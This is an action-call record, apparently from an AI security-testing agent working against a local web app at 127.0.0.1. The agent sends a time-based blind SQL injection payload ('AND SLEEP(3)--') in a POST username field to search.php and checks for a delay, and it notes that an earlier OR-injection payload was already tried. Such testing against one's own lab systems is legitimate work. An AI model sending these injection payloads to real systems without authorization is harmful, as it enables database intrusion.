# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送时间盲注Payload检查延迟

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check for time delay \u003e 3s","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=test' AND SLEEP(3)--","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:8080/search.php"},"human_readable_thought":"发送时间盲注Payload检查延迟","identifier":"search_sqli_payload2_sleep","next_movements":[{"id":"search_payload_1_or_injection","op":"done"},{"id":"search_payload_2_sleep_blind","op":"doing"}]}
```

